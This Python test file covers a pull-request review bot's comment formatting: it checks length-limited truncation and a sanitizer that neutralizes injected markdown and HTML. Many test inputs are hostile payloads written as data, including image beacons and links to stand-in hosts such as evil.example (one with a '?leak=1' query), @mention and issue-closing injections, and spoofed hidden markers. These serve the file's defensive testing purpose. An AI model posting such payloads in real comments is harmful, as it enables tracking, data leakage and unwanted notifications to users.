import random
import re
import time
import unittest
from unittest import mock

from test_pr_review import SHA, Base, posting_gh, put
import board
import commands
import comment_format as cf
from comment_format import comment_body, sanitize_comment
import findings as fd
import pr_review as pr

HEAD = len(cf.heading(SHA, "sonnet"))
EXTRA = "### Findings checklist\n" + "\n".join(f"- [ ] **A-F{i}** (medium) Finding number {i} (`a.py:{i}`)" for i in range(1, 30)) + "\n\n### Blocking\nA-F1: reason"


class LongReview(unittest.TestCase):
    def assert_kept(self, body):
        self.assertLessEqual(len(body), cf.MAX_COMMENT)
        self.assertTrue(body.endswith(EXTRA) or EXTRA in body, "the checklist and blocking section must survive")

    def test_everything_fits(self):
        body = cf.comment_body(SHA, "Review text.", "sonnet", EXTRA)
        self.assertEqual(body, cf.heading(SHA, "sonnet") + "Review text.\n\n" + EXTRA)

    def test_text_just_under_the_limit_is_cut_to_keep_the_checklist_and_says_so(self):
        text = "word " * ((cf.MAX_COMMENT - HEAD - 10) // 5)
        self.assertLessEqual(HEAD + len(text), cf.MAX_COMMENT)
        self.assertGreater(HEAD + len(text) + len(EXTRA) + 2, cf.MAX_COMMENT)
        body = cf.comment_body(SHA, text, "sonnet", EXTRA)
        self.assert_kept(body)
        self.assertTrue(body.endswith(EXTRA))
        self.assertIn(cf.TRUNCATED_NOTE, body)
        self.assertTrue(body.startswith(cf.heading(SHA, "sonnet") + "word word"))

    def test_text_already_over_the_limit_still_keeps_the_checklist(self):
        body = cf.comment_body(SHA, "x" * 100000, "sonnet", EXTRA)
        self.assert_kept(body)
        self.assertTrue(body.endswith(EXTRA))
        self.assertIn(cf.TRUNCATED_NOTE + "\n\n" + EXTRA, body)

    def test_without_extra_the_text_is_cut_to_exactly_the_limit(self):
        body = cf.comment_body(SHA, "x" * 100000, "sonnet")
        self.assertEqual(len(body), cf.MAX_COMMENT)
        self.assertTrue(body.endswith(cf.TRUNCATED_NOTE))

    def test_suggestion_fallback_is_replaced_by_a_note_not_dropped_silently(self):
        optional = "### Suggested changes\n" + "y" * 5000
        text = "t" * (cf.MAX_COMMENT - HEAD - len(EXTRA) - 100)
        body = cf.comment_body(SHA, text, "sonnet", EXTRA, optional=optional)
        self.assertEqual(body, cf.heading(SHA, "sonnet") + text + "\n\n" + EXTRA + cf.OMITTED_NOTE)
        small = cf.comment_body(SHA, "ok", "sonnet", EXTRA, optional=optional)
        self.assertTrue(small.endswith("\n\n" + EXTRA + "\n\n" + optional))

    def test_an_oversized_extra_is_cut_with_a_note_and_the_limit_holds(self):
        body = cf.comment_body(SHA, "text", "sonnet", "z" * 100000, optional="more")
        self.assertEqual(len(body), cf.MAX_COMMENT)
        self.assertTrue(body.endswith(cf.TRUNCATED_NOTE))

    def test_a_cut_never_leaves_a_code_block_open(self):
        text = "intro\n```python\n" + "code\n" * 20000
        body = cf.comment_body(SHA, text, "sonnet", EXTRA)
        self.assertEqual(body.count("```") % 2, 0)
        self.assertTrue(body.endswith(EXTRA))


LIVE = " `<img src=http://evil.example/p> @victim"


class CutAndBlankLines(unittest.TestCase):
    def setUp(self):
        commands.install(pr)

    def assert_inert(self, text):
        self.assertNotIn("<img", text)
        self.assertNotIn("![", text)
        self.assertNotIn("@victim", text)

    def test_only_a_space_or_tab_line_is_blank(self):
        for blank in ("\xa0", "\u2003", "\u3000", "\x1f"):
            listed = f"- a\n  ```\n{blank}\n  ![x](http://evil.example/?leak=1) <img src=http://evil.example/p> @victim\n  ```"
            with self.subTest(text=listed):
                self.assert_inert(comment_body(SHA, listed, "sonnet"))
            indented = f"{blank}\n    ```\n    x ``` @victim ```y\n    ```"
            with self.subTest(text=indented):
                self.assertIn("    \\`\\`\\`\n    x ``` @victim ```y\n    \\`\\`\\`", comment_body(SHA, indented, "sonnet"))

    def test_a_cut_through_a_code_span_does_not_make_its_content_live(self):
        pad = "a" * (cf.MAX_COMMENT - HEAD - len(cf.TRUNCATED_NOTE) - len(LIVE))
        body = comment_body(SHA, pad + LIVE + "`" + "b" * 100, "sonnet")
        self.assertLessEqual(len(body), cf.MAX_COMMENT)
        self.assertIn(cf.TRUNCATED_NOTE, body)
        self.assert_inert(body)

    def test_a_cut_command_answer_does_not_make_code_live(self):
        key = ("o/a", 1, SHA, "ask", "sonnet")
        head = len(commands.comment_text(key, {"question": "why", "text": ""}))
        pad = "a" * (cf.MAX_COMMENT - head - len(cf.TRUNCATED_NOTE) - len(LIVE))
        text = commands.comment_text(key, {"question": "why", "text": pad + LIVE + "`" + "b" * 100})
        self.assertLessEqual(len(text), cf.MAX_COMMENT)
        self.assertTrue(text.startswith("<!-- pr-review:ask:A -->") and text.endswith(cf.TRUNCATED_NOTE))
        self.assert_inert(text)

    def test_a_cut_of_the_apps_own_markdown_drops_a_half_code_span(self):
        extra = "<!-- kept -->\n- [ ] " + "t" * (cf.MAX_COMMENT - HEAD - 200) + "\n- [ ] " + "u" * 100 + LIVE + "`" + "v" * 100
        for room in range(len(extra) - 90, len(extra) - 60, 5):
            with self.subTest(room=room):
                out = cf.fit_extra(extra, room)
                self.assertLessEqual(len(out), room)
                self.assertTrue(out.startswith("<!-- kept -->") and out.endswith(cf.TRUNCATED_NOTE))
                self.assert_inert(out)

    def test_finding_details_cut_from_the_review_text_stay_inert(self):
        body = sanitize_comment("```\n1. **Null check missing** `a.py`\n<img src=http://evil.example/p> @victim\n```")
        out = board.explanation(body, {"path": "a.py", "title": "Null check missing"})
        self.assertIn("Null check missing", out)
        self.assertEqual(out, sanitize_comment(out))
        self.assertNotIn("<img", re.sub(r"(?ms)^```$.*?(?:^```$|\Z)", "", out))

    def test_long_hostile_input_is_sanitized_in_bounded_time(self):
        for text in ("-" * 60000 + "x", " ~~~a\n" * 10000 + "x"):
            with self.subTest(text=text[:8]):
                began = time.perf_counter()
                sanitize_comment(text)
                self.assertLess(time.perf_counter() - began, 6)
        self.assertLess(len(sanitize_comment("a " * 200000)), cf.MAX_INPUT + 100)

    def test_hostile_runs_are_neutralized_in_bounded_time(self):
        for text in ("[" * 60000, "![" * 30000, "!" * 150000, "-" * 150000 + "x", "." * 150000 + "x"):
            with self.subTest(text=text[:8]):
                began = time.perf_counter()
                cf.neutralize(text)
                self.assertLess(time.perf_counter() - began, 1)

    def test_a_cut_that_opens_a_long_span_keeps_the_text_before_it(self):
        cut = cf.fit(sanitize_comment("intro\n\nKEEP THIS TEXT\n\n`" + "<x" * 31000 + "`"), 59800)
        self.assertIn("KEEP THIS TEXT", cut)
        self.assertTrue(cut.endswith(cf.TRUNCATED_NOTE))
        self.assertTrue(50000 < len(cut) <= 59800, len(cut))

    def test_a_cut_that_barely_shrinks_ends_in_few_passes(self):
        keep = 59800 - len(cf.TRUNCATED_NOTE)
        safe = sanitize_comment("`" + "<x" * (keep // 5 + 1) + "![a](b)" * 6000 + "`")
        passes = []

        def counted(text):
            passes.append(len(text))
            self.assertLess(len(passes), 40)
            return sanitize_comment(text)

        with mock.patch.object(cf, "sanitize_comment", counted):
            cut = cf.fit(safe, 59800)
        self.assertTrue(cut.endswith(cf.TRUNCATED_NOTE))
        self.assertTrue(50000 < len(cut) <= 59800, len(cut))

    def test_a_text_that_keeps_exposing_the_next_glued_backtick_ends_in_few_passes(self):
        rng, text = random.Random(1), "https://github.com/<a >"
        while len(text) < 20000:
            text += "`" * rng.randint(1, 5) + "<a >"
        with mock.patch.object(cf, "sanitize_pass", wraps=cf.sanitize_pass) as passes:
            out = sanitize_comment(text + "\n\nthen @victim <img src=x>")
        self.assertLessEqual(passes.call_count, 12)
        self.assert_inert(out)
        self.assertNotIn("<a", out)
        self.assertEqual(sanitize_comment(out), out)

    def test_ordinary_review_text_keeps_its_code_spans(self):
        text = "Use `a<b>` and `@x` in <b>bold</b> at https://github.com/o/r `y`.\n```\ncode ` here\n```\n"
        with mock.patch.object(cf, "sanitize_pass", wraps=cf.sanitize_pass) as passes:
            out = sanitize_comment(text * 3)
        self.assertEqual(out, "Use `a<b>` and `@x` in bold at https://github.com/o/r `y`.\n```\ncode ` here\n```\n" * 3)
        self.assertLessEqual(passes.call_count, 3)

    def test_images_and_links_nested_in_unfinished_ones_stay_inert(self):
        for text in ("![a![b](http://evil.example/1)", "[a[b](http://evil.example/2)", "!![x](http://evil.example/3)", "![[x](http://evil.example/4)",
                     "[![x](http://evil.example/5)](http://evil.example/6)", "![a](http://evil.example/7", "[a](x [b](http://evil.example/8)",
                     "[a] ![b] [c](http://evil.example/9)"):
            with self.subTest(text=text):
                self.assert_inert(comment_body(SHA, text, "sonnet"))


class Posted(Base):
    def setUp(self):
        super().setUp()
        pr.update_settings({"comment_style": "separate"})

    def test_a_posted_long_review_still_carries_the_checklist(self):
        fd.save("o/a", 1, "sonnet", {"findings": [{"id": "F1", "title": "Null check", "path": "a.py", "line": 3, "severity": "high", "kind": "correctness",
                                                   "status": "open", "raised": SHA, "history": []}], "rounds": [{"sha": SHA}], "next": 2})
        put("sonnet", 100, text="a" * 70000)
        writes = []
        gh, gh_write = posting_gh(writes=writes)
        with mock.patch.object(pr, "gh", gh), mock.patch.object(pr, "gh_write", gh_write):
            pr.post_review("o/a", 1, SHA, "sonnet")
        body = next(w[2]["body"] for w in writes if w[1].endswith("/issues/1/comments"))
        self.assertLessEqual(len(body), cf.MAX_COMMENT)
        self.assertIn("- [ ] **A-F1**", body)
        self.assertIn(cf.TRUNCATED_NOTE, body)


ZW = "\u200b"


def shown_as_markdown(out):
    """`out` without the blocks that start at an unindented fence line and end at its closer, and without one-line code spans."""
    out = re.sub(r"(?ms)^(`{3,}|~{3,}).*?^\1[`~]*[ \t]*$", "", out)
    return re.sub(r"(?<![\\`])(`+)(?!`)[^\n]*?(?<!`)\1(?!`)", "", out)


class SanitizeCode(unittest.TestCase):
    def test_a_backtick_glued_to_an_address_does_not_open_a_code_span(self):
        live = " @victim closes o/r#1 <img src=http://evil.example/p> ![i](http://evil.example/i) [x](http://evil.example/x) <!-- hidden --> "
        for lead, close in (("https://github.com/o/r`", "`"), ("http://github.com/o/r`", "`"), ("FTP://GitHub.com/o/r``", "``"), ("(https://github.com/o/r`x", "`"),
                            ("<https://github.com/o/r`>", "`"), ("https://github.com/o/r<`", "`"), ("[a](https://github.com/`)", "`"),
                            ("https://github.com/o/r\xa0`", "`"), ("https://github.com/o/r`a`", "`"), ("www.github.com/o\xa0`", "`"), ("WWW.github.com/o`", "`")):
            with self.subTest(lead=lead):
                out = sanitize_comment("See " + lead + live + close)
                for markup in ("@victim", "<img", "![", "<!--", "](http://evil", "o/r#1"):
                    self.assertNotIn(markup, out)

    def test_a_closing_reference_after_a_glued_backtick_is_broken(self):
        self.assertEqual(sanitize_comment("See https://github.com/o/r` closes o/r#1 `"), f"See https://github.com/o/r\\` closes o/r#{ZW}1 \\`")

    def test_a_code_span_that_holds_an_address_stays_code(self):
        self.assertEqual(sanitize_comment("`https://github.com/o/r` @victim `x` at https://github.com/o/r `<b>`"),
                         f"`https://github.com/o/r` @{ZW}victim `x` at https://github.com/o/r `<b>`")

    def test_many_backticks_glued_to_one_address_take_bounded_time(self):
        began = time.perf_counter()
        sanitize_comment("https://github.com/" + "`a" * 30000)
        self.assertLess(time.perf_counter() - began, 2)

    def test_code_examples_are_kept_as_written(self):
        inline = "Use `std::vector<int>` and `@decorator`, see `www.example.com/#12` or ``a ` <b>`` instead."
        self.assertEqual(sanitize_comment(inline), inline)
        for mark in ("```", "~~~~"):
            fenced = f"Example:\n{mark}python\n@app.route('/')\ndef f(x: Dict<int>): return <b>1</b>  # #12 http://evil.io ![i](http://e/x.png)\n{mark}\nDone."
            self.assertEqual(sanitize_comment(fenced), fenced)

    def test_markup_around_and_wrapping_code_is_still_stripped(self):
        out = sanitize_comment("<b>x</b> `<i>` @bob\n```\n<i>\n```\n[`go`](http://evil.io) <img src=x> @amy #7 `@keep` http://evil.io/a")
        self.assertEqual(out, f"x `<i>` @{ZW}bob\n```\n<i>\n```\n`go`  @{ZW}amy #{ZW}7 `@keep` [link removed]")

    def test_an_unmatched_backtick_is_escaped_and_a_span_ends_with_its_line(self):
        self.assertEqual(sanitize_comment("a `b @c\n\nd` @e"), f"a \\`b @{ZW}c\n\nd\\` @{ZW}e")
        self.assertEqual(sanitize_comment("``` `x` <b>y</b>\n@m"), f"\\`\\`\\` `x` y\n@{ZW}m")

    def test_a_fence_is_closed_by_a_matching_line_and_an_open_one_is_closed_for_us(self):
        self.assertEqual(sanitize_comment("~~~\n@a\n~~~~\n@b"), f"~~~\n@a\n~~~~\n@{ZW}b")
        self.assertEqual(sanitize_comment("a\n```py\n@x <i>"), "a\n```py\n@x <i>\n```")
        body = comment_body("a" * 40, "text\n```py\n@x", "sonnet", extra="### Suggested changes")
        self.assertIn("@x\n```\n\n### Suggested changes", body)

    def test_text_that_only_looks_like_code_is_neutralized(self):
        cases = {
            "indented fence under a paragraph": "text\n    ```\n    @a <img src=//e.io/p>\n    ```",
            "indented closer": "```\nx\n      ```\n```\n@a <img src=//e.io/p>",
            "quoted fence closed outside the quote": "> ```\n@a <img src=//e.io/p>\n```",
            "fence left by its list item": "- item\n\n  ```\n@a <img src=//e.io/p>\n  ```",
            "span across list items": "see `x\n- @a <img src=//e.io/p>\n- y`",

            "re-formed tag": "<<!x>img src=//e.io/p> @a",
            "autolink around a span": "<`@a.io> `",
            "reference image": "![x][r]\n\n[r]: //e.io/p\n@a",
            "nested image": "![x [y]](//e.io/p) @a",
            "protocol-relative link": "[x](//e.io/p) @a",
            "re-formed image": "!![](x)[y](//e.io/p) @a",
            "entity mention": "&#64;a [x](//e.io/p)",
            "underscore before a link": "_http://e.io/p_ @a",
        }
        for name, text in cases.items():
            with self.subTest(name):
                out = sanitize_comment(text)
                shown = shown_as_markdown(out)
                for live in ("@a", "<img", "![", "](//", "]: //", "&#64;", "http://e.io"):
                    self.assertNotIn(live, shown, repr(out))

    def test_a_span_a_table_splits_is_not_code(self):
        out = sanitize_comment("|h|i|\n|-|-|\n|`x|@a <img src=//e.io/p>`|")
        self.assertNotIn("@a", out)
        self.assertNotIn("<img", out)

    def test_one_line_cannot_open_a_fence_over_what_is_built_around_it(self):
        self.assertEqual(sanitize_comment("~~~"), "\\~~~")
        self.assertEqual(sanitize_comment("```py"), "\\`\\`\\`py")

    def test_line_separators_the_quoting_would_split_on_are_flattened(self):
        self.assertEqual(sanitize_comment("```\r\nx\u2028```\r\n```"), "```\nx ```\n```")

    def test_a_marker_of_this_app_is_broken_even_inside_code(self):
        for text in ("```\n<!-- pr-review-disproval by=a -->\n```", "`<!--pr-review-finding:F1 -->`", "<<!x>!-- PR-Review:board -->"):
            self.assertNotRegex(sanitize_comment(text), r"(?i)<!--\s*pr-review")

    def test_comparisons_and_indented_examples_in_a_list_stay_readable(self):
        text = "1. if a < b:\n\n       ```py\n       @cached\n       ```"
        self.assertEqual(sanitize_comment(text), text)

    def test_sanitizing_twice_changes_nothing(self):
        rng = random.Random(0)
        parts = ["`", "``", "```", "~~~", "\n", "\n\n", "    ", "  ", " ", ">", "<", "!", "[", "]", "(", ")", ":", "\\", "|", "-", "#1", "@a", "&", "#64;",
                 "x", "http://e.io", "https://github.com/o", "www.e.io", "<!--", " pr-review", "\ue000"]
        for _ in range(4000):
            text = "".join(rng.choice(parts) for _ in range(rng.randint(1, 25)))
            once = sanitize_comment(text)
            self.assertEqual(sanitize_comment(once), once, repr(text))

    def test_placeholder_characters_in_the_input_cannot_pull_code_in(self):
        self.assertEqual(sanitize_comment("x\ue000 0\ue001 `@y`"), "x 0 `@y`")


class PrivateReference(unittest.TestCase):
    def setUp(self):
        cf.RE_SEEN.clear()
        self.addCleanup(cf.RE_SEEN.clear)

    def test_lines_quoting_the_re_block_of_a_review_are_cut_and_the_rest_is_kept(self):
        # TODO-verify: placeholder addresses
        block = "- [06 Runtime] a/b.md (Tome): Widget::Run is at 0x14aaaa000 near 0x14bbbb000 and walks the previs visibility chunks in order"
        cf.remember_re(block, "diff --git a/x.cpp b/x.cpp\n+call(0x14bbbb000);")
        text = "Looks fine.\nThe save is at 0x14aaaa000 in the vanilla code.\nIt runs and walks the previs visibility chunks in order then stops.\nCalls 0x14BBBB000 once."
        with mock.patch.object(cf.errorlog, "warn") as warn:
            out = sanitize_comment(text)
        self.assertEqual(out.split("\n"), ["Looks fine.", cf.RE_NOTICE, cf.RE_NOTICE, "Calls 0x14BBBB000 once."])
        warn.assert_called_once()

    def test_nothing_is_cut_when_no_review_put_re_text_in_a_prompt(self):
        self.assertEqual(sanitize_comment("The save is at 0x14aaaa000."), "The save is at 0x14aaaa000.")


if __name__ == "__main__":
    unittest.main()
